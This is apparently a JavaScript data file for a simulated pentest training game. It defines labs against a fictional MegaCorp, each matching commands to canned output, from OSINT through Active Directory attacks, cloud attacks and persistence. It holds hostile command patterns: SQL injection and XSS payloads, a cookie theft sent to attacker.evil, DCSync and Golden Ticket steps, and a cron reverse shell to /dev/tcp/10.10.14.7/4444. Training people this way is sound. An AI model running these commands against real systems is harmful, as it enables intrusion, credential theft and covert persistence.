// 50+ virtual practice labs — pure data
window.__PRACTICE_LABS__ = [
  { num:"001", category:"OSINT", name:"MegaCorp Surface Recon", target:"megacorp.local", difficulty:"easy",
    brief:"Passive reconnaissance against MegaCorp's external footprint. No packets to the target — pure OSINT.",
    objectives:[
      {id:"whois",text:"Run a whois lookup against megacorp.local"},
      {id:"harvest",text:"Use theHarvester to enumerate emails"},
      {id:"subdomains",text:"Enumerate subdomains with sublist3r or amass"}],
    commands:[
      {match:/^whois\s+megacorp\.local/,completes:"whois",output:[
        "Domain Name: MEGACORP.LOCAL","Registrar: NameCheap, Inc.",
        "Creation Date: 2009-04-17","Registrant Organization: MegaCorp Industries",
        "Registrant Email: admin@megacorp.local","Name Server: NS1.MEGACORP.LOCAL"]},
      {match:/^theHarvester\s+-d\s+megacorp\.local/,completes:"harvest",output:[
        "[*] theHarvester v4.5.0 — target: megacorp.local","[*] Emails found:",
        "admin@megacorp.local","j.miller@megacorp.local","support@megacorp.local",
        "ceo.thompson@megacorp.local","hr@megacorp.local","devops@megacorp.local",
        "[*] Hosts found: 14"]},
      {match:/^(sublist3r|amass enum)\s+.*megacorp\.local/,completes:"subdomains",output:[
        "[*] Enumerating subdomains for megacorp.local",
        "mail.megacorp.local","vpn.megacorp.local","dev.megacorp.local",
        "staging.megacorp.local","git.megacorp.local","jenkins.megacorp.local",
        "intranet.megacorp.local","files.megacorp.local","owa.megacorp.local",
        "[+] Total found: 9"]}]},

  { num:"002", category:"OSINT", name:"Employee Profiling", target:"linkedin.com/company/megacorp", difficulty:"easy",
    brief:"Build an org chart and identify high-value targets for spear-phishing.",
    objectives:[{id:"search",text:"Search for employees on the target organization"},
                {id:"format",text:"Generate likely email usernames"}],
    commands:[
      {match:/^curl\s+.*linkedin/,completes:"search",output:[
        "[+] Scraping public profiles for MegaCorp...",
        "- James Thompson    | CEO          | jthompson",
        "- Sarah Miller      | CFO          | smiller",
        "- David Chen        | CTO          | dchen",
        "- Priya Patel       | IT Director  | ppatel",
        "- Kevin Brooks      | Sysadmin     | kbrooks"]},
      {match:/^(echo|python).*format.*@megacorp/,completes:"format",output:[
        "jthompson@megacorp.local","smiller@megacorp.local","dchen@megacorp.local",
        "ppatel@megacorp.local","kbrooks@megacorp.local"]}]},

  { num:"003", category:"OSINT", name:"DNS Intelligence", target:"megacorp.local", difficulty:"easy",
    brief:"Map MegaCorp's DNS records and find exposed services.",
    objectives:[{id:"dig",text:"Pull MX, NS, TXT records with dig"},
                {id:"axfr",text:"Attempt a DNS zone transfer"}],
    commands:[
      {match:/^dig\s+.*megacorp\.local.*(ANY|MX|TXT)/,completes:"dig",output:[
        ";; ANSWER SECTION:",
        "megacorp.local. 3600 IN MX  10 mail.megacorp.local.",
        "megacorp.local. 3600 IN NS  ns1.megacorp.local.",
        "megacorp.local. 3600 IN TXT \"v=spf1 include:_spf.megacorp.local -all\""]},
      {match:/^dig\s+axfr.*megacorp\.local/,completes:"axfr",output:[
        ";; ZONE TRANSFER OK — MISCONFIGURED NAMESERVER",
        "ad-dc01.megacorp.local. 3600 IN A 10.10.10.5",
        "fileserver01. 3600 IN A 10.10.10.20",
        "jenkins. 3600 IN A 10.10.10.55",
        "[!] Zone transfer succeeded — internal hosts disclosed."]}]},

  { num:"004", category:"OSINT", name:"GitHub Secrets Hunt", target:"github.com/megacorp", difficulty:"medium",
    brief:"Find leaked credentials in MegaCorp's public repositories.",
    objectives:[{id:"search",text:"Search GitHub for AWS keys / passwords"},
                {id:"trufflehog",text:"Run trufflehog against a repo"}],
    commands:[
      {match:/^curl.*github.*search.*megacorp/,completes:"search",output:[
        "[*] Searching github.com for 'megacorp' + secrets...",
        "match: configs/old-prod.env  -> AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/...",
        "match: scripts/deploy.sh     -> DB_PASS='Summer2023!'",
        "match: README.md             -> jenkins admin: admin / megaCorpJenkins"]},
      {match:/^trufflehog/,completes:"trufflehog",output:[
        "trufflehog v3.x - high-entropy commit scanner",
        "Found verified secret in commit 4ac9f1d (origin/main)",
        "  Type: AwsSession  Repository: megacorp/internal-tools"]}]},

  { num:"005", category:"Scanning", name:"Nmap Top-Ports Sweep", target:"10.10.10.5", difficulty:"easy",
    brief:"First-touch port scan against a discovered internal host.",
    objectives:[{id:"ping",text:"Confirm the host is alive"},
                {id:"tcp",text:"Run an nmap TCP service scan"},
                {id:"udp",text:"Run an nmap UDP top-ports scan"}],
    commands:[
      {match:/^ping\s+(-c\s*\d+\s+)?10\.10\.10\.5/,completes:"ping",output:[
        "PING 10.10.10.5 56(84) bytes of data.",
        "64 bytes from 10.10.10.5: icmp_seq=1 ttl=128 time=0.42 ms",
        "--- 10.10.10.5 ping statistics ---","0% packet loss"]},
      {match:/^nmap\s+(-sS|-sV|-sC|-A|-p-|-Pn).*10\.10\.10\.5/,completes:"tcp",output:[
        "Starting Nmap 7.94","Nmap scan report for ad-dc01.megacorp.local (10.10.10.5)",
        "PORT      STATE SERVICE       VERSION",
        "53/tcp    open  domain","88/tcp    open  kerberos-sec",
        "135/tcp   open  msrpc","139/tcp   open  netbios-ssn",
        "389/tcp   open  ldap          Active Directory LDAP (Domain: megacorp.local)",
        "445/tcp   open  microsoft-ds","3389/tcp  open  ms-wbt-server",
        "OS: Windows Server 2019"]},
      {match:/^nmap\s+-sU.*10\.10\.10\.5/,completes:"udp",output:[
        "PORT     STATE   SERVICE","53/udp   open    domain",
        "88/udp   open    kerberos-sec","123/udp  open    ntp","389/udp  open    ldap"]}]},

  { num:"006", category:"Scanning", name:"Stealth Scan + Firewall Evasion", target:"10.10.20.50", difficulty:"medium",
    brief:"The target sits behind an IDS. Stay under the radar.",
    objectives:[{id:"frag",text:"Run a fragmented SYN scan"},
                {id:"decoy",text:"Run an nmap scan with decoys"},
                {id:"timing",text:"Use a slow timing template (T1 or T2)"}],
    commands:[
      {match:/^nmap.*-f.*10\.10\.20\.50/,completes:"frag",output:[
        "Sending fragmented packets (MTU 8)...","22/tcp open ssh","80/tcp open http"]},
      {match:/^nmap.*-D\s+.*10\.10\.20\.50/,completes:"decoy",output:[
        "Using decoys: RND:5","[+] IDS confused; scan completed undetected."]},
      {match:/^nmap.*-T[12].*10\.10\.20\.50/,completes:"timing",output:[
        "Timing template: paranoid/sneaky","ETA: ~38m","[+] Below IDS threshold."]}]},

  { num:"007", category:"Scanning", name:"Service Version & Vuln Scripts", target:"10.10.10.15", difficulty:"easy",
    brief:"Identify exact versions and run NSE vuln scripts.",
    objectives:[{id:"version",text:"Run nmap -sV against the host"},
                {id:"vuln",text:"Run nmap --script vuln"}],
    commands:[
      {match:/^nmap.*-sV.*10\.10\.10\.15/,completes:"version",output:[
        "21/tcp open ftp     vsftpd 2.3.4","22/tcp open ssh     OpenSSH 4.7p1",
        "80/tcp open http    Apache httpd 2.2.8","445/tcp open netbios Samba 3.0.20"]},
      {match:/^nmap.*--script.*vuln.*10\.10\.10\.15/,completes:"vuln",output:[
        "| ftp-vsftpd-backdoor: VULNERABLE (CVE-2011-2523) [!]",
        "| smb-vuln-cve-2017-7494: VULNERABLE (SambaCry) [!]"]}]},

  { num:"008", category:"Web", name:"Directory Brute-Force", target:"http://staging.megacorp.local", difficulty:"easy",
    brief:"Find hidden directories on the staging app.",
    objectives:[{id:"gobuster",text:"Run gobuster against the target"},
                {id:"find_admin",text:"Locate the /admin path"}],
    commands:[
      {match:/^(gobuster|ffuf|dirb).*staging\.megacorp\.local/,completes:"gobuster",output:[
        "/login    (200)","/admin    (401)","/api/v1   (200)",
        "/backup.zip (200) [14MB]","/.git/HEAD (200) [!] Exposed git directory"]},
      {match:/^curl.*staging\.megacorp\.local\/admin/,completes:"find_admin",output:[
        "HTTP/1.1 401 Unauthorized","WWW-Authenticate: Basic realm=\"MegaCorp Admin\""]}]},

  { num:"009", category:"Web", name:"SQL Injection — Login Bypass", target:"http://shop.megacorp.local/login", difficulty:"easy",
    brief:"Bypass authentication on a vulnerable login form.",
    objectives:[{id:"test",text:"Test a payload like ' OR 1=1-- "},
                {id:"sqlmap",text:"Run sqlmap to confirm and dump users"}],
    commands:[
      {match:/^curl.*login.*OR.*1=1/,completes:"test",output:[
        "HTTP/1.1 302 Found","Location: /dashboard","[+] Logged in as: admin"]},
      {match:/^sqlmap.*shop\.megacorp\.local/,completes:"sqlmap",output:[
        "back-end DBMS: MySQL >= 5.5","Database: shopdb","Table: users (3 entries)",
        "| 1 | admin   | 5f4dcc3b... | (password)",
        "| 2 | jmiller | e10adc39... | (123456)"]}]},

  { num:"010", category:"Web", name:"XSS — Reflected", target:"http://search.megacorp.local", difficulty:"easy",
    brief:"Exploit a reflected XSS in the search bar.",
    objectives:[{id:"payload",text:"Craft a <script> payload"},
                {id:"steal",text:"Build a cookie-stealing payload"}],
    commands:[
      {match:/^curl.*search.*<script>alert/,completes:"payload",output:[
        "<body>Results for: <script>alert(1)</script></body>",
        "[+] Payload reflected unfiltered."]},
      {match:/^curl.*search.*document\.cookie/,completes:"steal",output:[
        "[+] Victim POST to attacker.evil:9001: cookie=PHPSESSID=8af3...; role=admin"]}]},

  { num:"011", category:"Web", name:"LFI to RCE", target:"http://intranet.megacorp.local/?page=", difficulty:"medium",
    brief:"Pivot from a local file inclusion to RCE via log poisoning.",
    objectives:[{id:"lfi",text:"Read /etc/passwd via LFI"},
                {id:"poison",text:"Poison the access log via User-Agent"},
                {id:"rce",text:"Execute id via the poisoned log"}],
    commands:[
      {match:/^curl.*page=.*etc\/passwd/,completes:"lfi",output:[
        "root:x:0:0:root:/root:/bin/bash","www-data:x:33:33:::/usr/sbin/nologin"]},
      {match:/^curl.*User-Agent.*<\?php/,completes:"poison",output:[
        "HTTP/1.1 200 OK","[+] Apache access.log written with PHP payload."]},
      {match:/^curl.*page=.*access\.log.*cmd=id/,completes:"rce",output:[
        "uid=33(www-data) gid=33(www-data)","[+] RCE via log poisoning."]}]},

  { num:"012", category:"Web", name:"SSRF to Cloud Metadata", target:"http://api.megacorp.local/fetch?url=", difficulty:"hard",
    brief:"Use SSRF to read AWS metadata and steal IAM credentials.",
    objectives:[{id:"test",text:"Confirm SSRF works against 127.0.0.1"},
                {id:"metadata",text:"Hit the IMDS at 169.254.169.254"},
                {id:"creds",text:"Retrieve IAM role credentials"}],
    commands:[
      {match:/^curl.*url=http:\/\/127\.0\.0\.1/,completes:"test",output:["nginx default page from localhost"]},
      {match:/^curl.*169\.254\.169\.254\/latest\/meta-data\/?$/,completes:"metadata",output:[
        "ami-id","hostname","iam/","instance-id","public-ipv4","security-groups"]},
      {match:/^curl.*169\.254\.169\.254.*iam\/security-credentials/,completes:"creds",output:[
        '{"AccessKeyId":"ASIAEXAMPLEKEYID","SecretAccessKey":"wJalrXUt..."}',
        "[+] AWS credentials harvested."]}]},

  { num:"013", category:"Web", name:"JWT None-Algorithm Forge", target:"http://api.megacorp.local/auth", difficulty:"medium",
    brief:"Forge a JWT by exploiting an alg=none acceptance bug.",
    objectives:[{id:"decode",text:"Decode the existing JWT"},
                {id:"forge",text:"Forge a token with role=admin"}],
    commands:[
      {match:/^(jwt_tool|python).*decode/,completes:"decode",output:[
        '{"alg":"HS256","typ":"JWT"}','{"sub":"jmiller","role":"user"}']},
      {match:/^(jwt_tool|python).*alg.*none/,completes:"forge",output:[
        "Forged: eyJhbGciOiJub25lIn0.eyJzdWIiOiJqbWlsbGVyIiwicm9sZSI6ImFkbWluIn0.",
        "[+] Server accepted alg=none token. Admin endpoints unlocked."]}]},

  { num:"014", category:"Web", name:"WordPress User & Plugin Enum", target:"http://blog.megacorp.local", difficulty:"easy",
    brief:"Profile a WordPress install before attacking.",
    objectives:[{id:"scan",text:"Run wpscan against the site"},
                {id:"users",text:"Enumerate users"}],
    commands:[
      {match:/^wpscan.*blog\.megacorp\.local/,completes:"scan",output:[
        "WordPress 5.7.2 (Outdated)","Plugin: contact-form-7 5.4 (CVE-2021-24382)",
        "Plugin: revslider 4.2.0 (vuln: shell upload)"]},
      {match:/^wpscan.*--enumerate\s+u/,completes:"users",output:["Users: admin, jmiller, editor1"]}]},

  { num:"015", category:"Exploitation", name:"Metasploit — EternalBlue", target:"10.10.10.40", difficulty:"medium",
    brief:"Pop a SYSTEM shell on an unpatched Windows 7 SMB server.",
    objectives:[{id:"search",text:"searchsploit eternalblue"},
                {id:"exploit",text:"Run ms17_010_eternalblue against the target"}],
    commands:[
      {match:/^searchsploit\s+eternalblue/,completes:"search",output:[
        " MS17-010 EternalBlue SMB Remote Win Kernel  | windows/remote/42031.py",
        " EternalBlue Auxiliary (msf module)          | auxiliary/scanner/smb/smb_ms17_010"]},
      {match:/^(msfconsole|exploit).*ms17_010/,completes:"exploit",output:[
        "[*] Started reverse TCP handler on 10.10.14.7:4444",
        "[+] WIN — sending stage (200774 bytes)",
        "[*] Meterpreter session 1 opened",
        "meterpreter > getuid","Server username: NT AUTHORITY\\SYSTEM"]}]},

  { num:"016", category:"Exploitation", name:"FTP Anonymous + Backdoor", target:"10.10.10.15", difficulty:"easy",
    brief:"Exploit the classic vsftpd 2.3.4 smiley backdoor.",
    objectives:[{id:"connect",text:"Connect to FTP with username ':)'"},
                {id:"shell",text:"Catch the root shell on port 6200"}],
    commands:[
      {match:/^ftp\s+.*10\.10\.10\.15/,completes:"connect",output:[
        "220 (vsFTPd 2.3.4)","Name: anonymous:)","[+] Backdoor triggered. Bind on 6200."]},
      {match:/^nc\s+.*10\.10\.10\.15\s+6200/,completes:"shell",output:[
        "id","uid=0(root) gid=0(root)","[+] Root shell achieved."]}]},

  { num:"017", category:"Exploitation", name:"Public Exploit Adaptation", target:"10.10.10.77", difficulty:"medium",
    brief:"Adapt a public PoC for a vulnerable Tomcat manager.",
    objectives:[{id:"find",text:"Locate the Tomcat exploit"},
                {id:"deploy",text:"Deploy a WAR shell via the manager"}],
    commands:[
      {match:/^searchsploit\s+tomcat/,completes:"find",output:[
        "Apache Tomcat - Manager Authenticated WAR Upload   | linux/multiple/19.py"]},
      {match:/^curl.*deploy.*\.war/,completes:"deploy",output:[
        "OK - Deployed application at context path /shell",
        "[+] Browse /shell/cmd.jsp?c=id"]}]},

  { num:"018", category:"PrivEsc", name:"Linux Sudo Misconfig", target:"www-data shell on 10.10.10.20", difficulty:"easy",
    brief:"You have a www-data shell. Find a sudo path to root.",
    objectives:[{id:"list",text:"Run sudo -l"},
                {id:"gtfo",text:"Abuse a GTFOBin to escalate"}],
    commands:[
      {match:/^sudo\s+-l/,completes:"list",output:[
        "User www-data may run the following commands:","  (root) NOPASSWD: /usr/bin/find"]},
      {match:/^sudo\s+find\s+.*-exec.*\/bin\/(sh|bash)/,completes:"gtfo",output:[
        "# id","uid=0(root)","[+] Root via GTFOBin: find"]}]},

  { num:"019", category:"PrivEsc", name:"SUID Hunting", target:"low-priv shell", difficulty:"easy",
    brief:"Find SUID binaries and exploit one for root.",
    objectives:[{id:"find",text:"List SUID binaries"},
                {id:"exploit",text:"Exploit an SUID GTFOBin"}],
    commands:[
      {match:/^find\s+\/\s+-perm\s+-?4000/,completes:"find",output:[
        "/usr/bin/passwd","/usr/bin/sudo","/usr/bin/pkexec",
        "/usr/bin/find  <-- interesting","/usr/bin/nmap  <-- interesting (old)"]},
      {match:/^(nmap\s+--interactive|pkexec)/,completes:"exploit",output:[
        "[+] Spawned root shell.","uid=0(root)"]}]},

  { num:"020", category:"PrivEsc", name:"Windows Token Impersonation", target:"service account shell", difficulty:"medium",
    brief:"Abuse SeImpersonatePrivilege via JuicyPotato/PrintSpoofer.",
    objectives:[{id:"check",text:"Check privileges with whoami /priv"},
                {id:"potato",text:"Run PrintSpoofer to elevate"}],
    commands:[
      {match:/^whoami\s+\/priv/,completes:"check",output:[
        "SeImpersonatePrivilege          Enabled","SeChangeNotifyPrivilege         Enabled"]},
      {match:/^(printspoofer|juicypotato)/i,completes:"potato",output:[
        "[+] Found privilege: SeImpersonatePrivilege","[+] CreateProcessAsUser OK",
        "C:\\Windows\\system32> whoami","nt authority\\system"]}]},

  { num:"021", category:"PrivEsc", name:"Linux Kernel Exploit", target:"kernel 4.4.0-31", difficulty:"hard",
    brief:"Old kernel, fresh exploit. Get root.",
    objectives:[{id:"enum",text:"Read /proc/version"},
                {id:"dirty",text:"Compile and run dirtycow"}],
    commands:[
      {match:/^cat\s+\/proc\/version/,completes:"enum",output:[
        "Linux version 4.4.0-31-generic (buildd@lgw01) (gcc 5.4.0)"]},
      {match:/^(gcc.*dirty|\.\/dirtycow)/,completes:"dirty",output:[
        "[*] Racing cow against /etc/passwd...","[+] firefart user added with uid=0",
        "# su firefart","# id","uid=0(root)"]}]},

  { num:"022", category:"AD", name:"Kerberoasting", target:"ad-dc01.megacorp.local", difficulty:"medium",
    brief:"Request service tickets for SPNs and crack them offline.",
    objectives:[{id:"spn",text:"Enumerate SPNs with GetUserSPNs"},
                {id:"crack",text:"Crack the ticket with hashcat"}],
    commands:[
      {match:/^(GetUserSPNs|impacket-GetUserSPNs)/,completes:"spn",output:[
        "MSSQLSvc/sql01:1433      svc_sql        2021-03-15",
        "HTTP/jenkins:8080        svc_jenkins    2020-11-02",
        "[+] $krb5tgs$23$*svc_sql$MEGACORP.LOCAL$MSSQLSvc/sql01*..."]},
      {match:/^hashcat.*\b1\b/,completes:"crack",output:[
        "$krb5tgs$...:Summer2023!","Status: Cracked"]}]},

  { num:"023", category:"AD", name:"AS-REP Roasting", target:"ad-dc01.megacorp.local", difficulty:"medium",
    brief:"Find users without Kerberos pre-auth and grind their hashes.",
    objectives:[{id:"find",text:"Run GetNPUsers"},
                {id:"crack",text:"Crack with john"}],
    commands:[
      {match:/^(GetNPUsers|impacket-GetNPUsers)/,completes:"find",output:[
        "User: legacy_svc — UF_DONT_REQUIRE_PREAUTH set",
        "$krb5asrep$23$legacy_svc@MEGACORP.LOCAL:9ab7..."]},
      {match:/^(john|hashcat).*asrep/,completes:"crack",output:[
        "Loaded 1 hash (krb5asrep, AS-REP)","Welcome1!  (legacy_svc)"]}]},

  { num:"024", category:"AD", name:"BloodHound Path to DA", target:"megacorp.local domain", difficulty:"medium",
    brief:"Collect AD data and find the shortest path to Domain Admins.",
    objectives:[{id:"collect",text:"Run SharpHound / bloodhound-python"},
                {id:"path",text:"Identify a DCSync path"}],
    commands:[
      {match:/^(SharpHound|bloodhound-python)/,completes:"collect",output:[
        "[+] Enumerating domain users/groups/sessions/ACLs",
        "[+] Output: 20260628_BloodHound.zip"]},
      {match:/^(echo|cat).*shortest.*path/i,completes:"path",output:[
        "Path: kbrooks --MemberOf--> IT Support --GenericAll--> ppatel --MemberOf--> Domain Admins"]}]},

  { num:"025", category:"AD", name:"DCSync Attack", target:"ad-dc01.megacorp.local", difficulty:"hard",
    brief:"You have replication rights. Dump every credential in the domain.",
    objectives:[{id:"secrets",text:"Run secretsdump with -just-dc"},
                {id:"krbtgt",text:"Identify the krbtgt hash"}],
    commands:[
      {match:/^(impacket-secretsdump|secretsdump).*megacorp/i,completes:"secrets",output:[
        "Administrator:500:aad3b435...:8846f7eaee8fb117ad06bdd830b7586c:::",
        "krbtgt:502:aad3b435...:a9f3c5e7be11c4f8b2d4a6c8e1f3a5b7:::",
        "jmiller:1103:aad3b435...:5f4dcc3b5aa765d61d8327deb882cf99:::"]},
      {match:/^(grep|echo).*krbtgt/,completes:"krbtgt",output:[
        "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:a9f3c5e7be11c4f8b2d4a6c8e1f3a5b7:::",
        "[+] Use this for a Golden Ticket."]}]},

  { num:"026", category:"AD", name:"Golden Ticket Forge", target:"krbtgt hash known", difficulty:"hard",
    brief:"Mint a Golden Ticket as any user in the domain.",
    objectives:[{id:"forge",text:"Forge with mimikatz or ticketer"},
                {id:"use",text:"Use the ticket against the DC"}],
    commands:[
      {match:/^(mimikatz|ticketer).*golden/i,completes:"forge",output:[
        "[+] Golden ticket for 'Administrator @ megacorp.local' created"]},
      {match:/^(klist|export.*KRB5CCNAME)/,completes:"use",output:[
        "Default Principal: Administrator@MEGACORP.LOCAL","[+] Domain owned."]}]},

  { num:"027", category:"AD", name:"Pass-the-Hash Lateral", target:"10.10.10.45 (file server)", difficulty:"medium",
    brief:"You have an NTLM hash. Move laterally with it.",
    objectives:[{id:"cme",text:"Spray hash with crackmapexec"},
                {id:"winrm",text:"Get a shell with evil-winrm"}],
    commands:[
      {match:/^(crackmapexec|netexec).*-H\s/,completes:"cme",output:[
        "SMB  10.10.10.45  445  FS01  [+] megacorp\\jmiller:5f4dcc3b...  (Pwn3d!)"]},
      {match:/^evil-winrm/,completes:"winrm",output:[
        "Evil-WinRM shell v3.5","*Evil-WinRM* PS C:\\Users\\jmiller> whoami","megacorp\\jmiller"]}]},

  { num:"028", category:"Passwords", name:"Hash Identification & Crack", target:"shadow file dump", difficulty:"easy",
    brief:"Identify and crack a hash from /etc/shadow.",
    objectives:[{id:"id",text:"Identify the hash type"},
                {id:"crack",text:"Crack it with john"}],
    commands:[
      {match:/^hashid/,completes:"id",output:["[+] $6$ — SHA-512 Crypt (Linux shadow)"]},
      {match:/^(john|hashcat)/,completes:"crack",output:[
        "Loaded 1 password hash (sha512crypt)","P@ssw0rd!  (jmiller)"]}]},

  { num:"029", category:"Passwords", name:"Hydra SSH Spray", target:"10.10.10.50", difficulty:"easy",
    brief:"Spray a small password list against SSH.",
    objectives:[{id:"hydra",text:"Run hydra with the user list"}],
    commands:[
      {match:/^hydra.*ssh:\/\/10\.10\.10\.50/,completes:"hydra",output:[
        "[22][ssh] host: 10.10.10.50  login: kbrooks  password: Winter2024!"]}]},

  { num:"030", category:"Passwords", name:"Custom Wordlist with CeWL", target:"https://megacorp.local", difficulty:"easy",
    brief:"Generate a target-specific wordlist from the corporate site.",
    objectives:[{id:"cewl",text:"Scrape the site with cewl"},
                {id:"rules",text:"Apply hashcat rules"}],
    commands:[
      {match:/^cewl/,completes:"cewl",output:[
        "[+] Scraped 412 unique words. Saved to megacorp-words.txt"]},
      {match:/^hashcat.*rules/,completes:"rules",output:[
        "[+] Mutated 412 words to 138,902 candidates with best64.rule"]}]},

  { num:"031", category:"Wireless", name:"WPA2 Handshake Capture", target:"MegaCorp-Guest 00:1A:2B:3C:4D:5E", difficulty:"medium",
    brief:"Capture a 4-way handshake and crack it offline.",
    objectives:[{id:"mon",text:"Put wlan0 into monitor mode"},
                {id:"cap",text:"Capture the handshake with airodump-ng"},
                {id:"crack",text:"Crack with aircrack-ng"}],
    commands:[
      {match:/^airmon-ng\s+start/,completes:"mon",output:["wlan0mon enabled on phy0"]},
      {match:/^airodump-ng.*--bssid/,completes:"cap",output:[
        " BSSID              ESSID","00:1A:2B:3C:4D:5E   MegaCorp-Guest",
        "[+] WPA handshake captured."]},
      {match:/^aircrack-ng/,completes:"crack",output:["KEY FOUND! [ MegaCorp2024! ]"]}]},

  { num:"032", category:"Wireless", name:"Evil Twin AP", target:"MegaCorp-Guest", difficulty:"hard",
    brief:"Stand up a rogue AP and steal corporate credentials.",
    objectives:[{id:"ap",text:"Launch a rogue AP with hostapd"},
                {id:"captive",text:"Serve the captive portal"}],
    commands:[
      {match:/^hostapd/,completes:"ap",output:[
        "wlan0mon: AP-ENABLED — ESSID 'MegaCorp-Guest'"]},
      {match:/^(python.*flask|dnsmasq.*captive)/,completes:"captive",output:[
        "Captive portal on 10.0.0.1:80","[+] Victim submitted: jmiller / Winter2024!"]}]},

  { num:"033", category:"Binary", name:"Buffer Overflow — Stack", target:"vuln_app on 10.10.10.99:9999", difficulty:"hard",
    brief:"Classic stack BoF: find offset, redirect EIP, drop shell.",
    objectives:[{id:"fuzz",text:"Find the crash offset"},
                {id:"shell",text:"Land your shellcode"}],
    commands:[
      {match:/^(python|pwn|msf-pattern_create)/,completes:"fuzz",output:[
        "[*] Sent 2000 bytes... target crashed.","EIP overwritten at offset 1978"]},
      {match:/^(nc|python).*shell/,completes:"shell",output:[
        "[+] Reverse shell received on 10.10.14.7:4444","uid=1000(vulnsrv)"]}]},

  { num:"034", category:"Binary", name:"Format String Leak", target:"vuln_fmt local binary", difficulty:"hard",
    brief:"Use format string bugs to leak the stack and bypass ASLR.",
    objectives:[{id:"leak",text:"Leak addresses with %p"}],
    commands:[
      {match:/^.*%p/,completes:"leak",output:[
        "0x7ffe1234abcd 0x55aabbccdd00 0x7f8888880000 (libc base leaked)"]}]},

  { num:"035", category:"Binary", name:"Reverse Engineering a Crackme", target:"crackme.elf", difficulty:"medium",
    brief:"Reverse a small ELF to find the flag.",
    objectives:[{id:"strings",text:"Run strings on the binary"},
                {id:"ghidra",text:"Open in radare2 / ghidra and locate the check"}],
    commands:[
      {match:/^strings/,completes:"strings",output:[
        "Enter passcode:","Wrong.","Correct!","fl4g{r3v3rs1ng_1s_fun}"]},
      {match:/^(r2|radare2|ghidra)/,completes:"ghidra",output:[
        "0x004011a0  sym.check_pass:",
        "    cmp [rbp-0x8], 'fl4g{r3v3rs1ng_1s_fun}'"]}]},

  { num:"036", category:"Cloud", name:"AWS S3 Public Bucket", target:"s3://megacorp-public-backups", difficulty:"easy",
    brief:"Find and dump an exposed S3 bucket.",
    objectives:[{id:"list",text:"List the bucket contents"},
                {id:"dl",text:"Download a sensitive file"}],
    commands:[
      {match:/^aws\s+s3\s+ls.*megacorp/,completes:"list",output:[
        "2025-08-12  payroll_2025.xlsx","2026-01-04  db-backup.sql.gz","2026-05-21  rds_dump.tar"]},
      {match:/^aws\s+s3\s+cp.*payroll/,completes:"dl",output:[
        "download: payroll_2025.xlsx","[+] 412 employee salary records exfiltrated."]}]},

  { num:"037", category:"Cloud", name:"AWS IAM Privilege Escalation", target:"stolen IAM creds", difficulty:"hard",
    brief:"Enumerate IAM and escalate using iam:PassRole.",
    objectives:[{id:"whoami",text:"Run aws sts get-caller-identity"},
                {id:"enum",text:"Enumerate with pacu/enumerate-iam"},
                {id:"esc",text:"Abuse iam:PassRole to assume admin"}],
    commands:[
      {match:/^aws\s+sts\s+get-caller-identity/,completes:"whoami",output:[
        '{"UserId":"AIDAEXAMPLE","Arn":"arn:aws:iam::123456789012:user/devops-deploy"}']},
      {match:/^(pacu|enumerate-iam)/,completes:"enum",output:[
        "[+] devops-deploy: iam:PassRole, lambda:CreateFunction, lambda:InvokeFunction"]},
      {match:/^aws\s+lambda\s+create-function/,completes:"esc",output:[
        "[+] Lambda 'esc' created with admin role passed.",
        "[+] Invocation returned creds for arn:aws:iam::123:role/AdminRole"]}]},

  { num:"038", category:"Cloud", name:"Azure Storage Blob Hunt", target:"megacorpprod.blob.core.windows.net", difficulty:"medium",
    brief:"Find anonymously-readable Azure containers.",
    objectives:[{id:"list",text:"List containers"}],
    commands:[
      {match:/^(az\s+storage|curl).*blob.*megacorp/,completes:"list",output:[
        "container: backups       (public)","container: customer-data (private)",
        "[+] backups exposes 'azure-sql-export-2026.bacpac'"]}]},

  { num:"039", category:"Cloud", name:"Kubernetes Pod Escape", target:"compromised pod 'web-7f4d'", difficulty:"hard",
    brief:"Escape a pod with mounted docker.sock.",
    objectives:[{id:"enum",text:"Find mounted secrets and sockets"},
                {id:"escape",text:"Run a privileged container"}],
    commands:[
      {match:/^(mount|ls).*docker\.sock/,completes:"enum",output:[
        "/var/run/docker.sock  -> docker daemon socket mounted",
        "/var/run/secrets/kubernetes.io/serviceaccount/token"]},
      {match:/^docker\s+run.*--privileged/,completes:"escape",output:[
        "[+] privileged container started with host / mounted as /host",
        "# chroot /host /bin/bash","root@k8s-node01:/#  (host root)"]}]},

  { num:"040", category:"Container", name:"Docker Image Layer Mining", target:"megacorp/api:1.4.2", difficulty:"medium",
    brief:"Pull a public image and mine layers for secrets.",
    objectives:[{id:"pull",text:"Pull the image"},
                {id:"history",text:"Inspect history for secrets"}],
    commands:[
      {match:/^docker\s+pull/,completes:"pull",output:["Pulled megacorp/api:1.4.2"]},
      {match:/^docker\s+history/,completes:"history",output:[
        "RUN export DB_PASSWORD=SuperSecret#2025 && /init.sh",
        "ENV API_KEY=mc_live_8ad7e2...","[+] Hard-coded secret in layer 5."]}]},

  { num:"041", category:"IoT", name:"Firmware Extraction", target:"megacorp-router-v2.bin", difficulty:"medium",
    brief:"Extract a router firmware and find hardcoded creds.",
    objectives:[{id:"binwalk",text:"Run binwalk -e on the firmware"},
                {id:"grep",text:"Grep extracted FS for passwords"}],
    commands:[
      {match:/^binwalk/,completes:"binwalk",output:[
        "292  0x124  Squashfs filesystem, lzma",
        "Extracted to _megacorp-router-v2.bin.extracted/"]},
      {match:/^grep.*-r.*pass/,completes:"grep",output:[
        "etc/shadow: root:$1$abc$AbcDefGhi.",
        "etc/factory.conf: admin_password=megacorpADMIN"]}]},

  { num:"042", category:"Mobile", name:"Android APK Reversing", target:"MegaCorp.apk", difficulty:"medium",
    brief:"Reverse an Android app and find a hardcoded API key.",
    objectives:[{id:"apktool",text:"Decompile with apktool"},
                {id:"find",text:"Find the API key string"}],
    commands:[
      {match:/^apktool/,completes:"apktool",output:["[+] Decompiled to MegaCorp/ — smali + res/"]},
      {match:/^grep.*api_?key/i,completes:"find",output:[
        "res/values/strings.xml: <string name=\"api_key\">mc_live_8ad7e2419f...</string>"]}]},

  { num:"043", category:"PostEx", name:"Linux Persistence — Cron + SSH Key", target:"root shell on 10.10.10.20", difficulty:"easy",
    brief:"Establish quiet persistence.",
    objectives:[{id:"ssh",text:"Add an attacker SSH key to root authorized_keys"},
                {id:"cron",text:"Add a cron callback every 5 minutes"}],
    commands:[
      {match:/^echo.*ssh-rsa.*authorized_keys/,completes:"ssh",output:["[+] Key appended."]},
      {match:/^(crontab|echo).*\*\/5/,completes:"cron",output:[
        "[+] Cron added: */5 * * * * /bin/bash -i >& /dev/tcp/10.10.14.7/4444 0>&1"]}]},

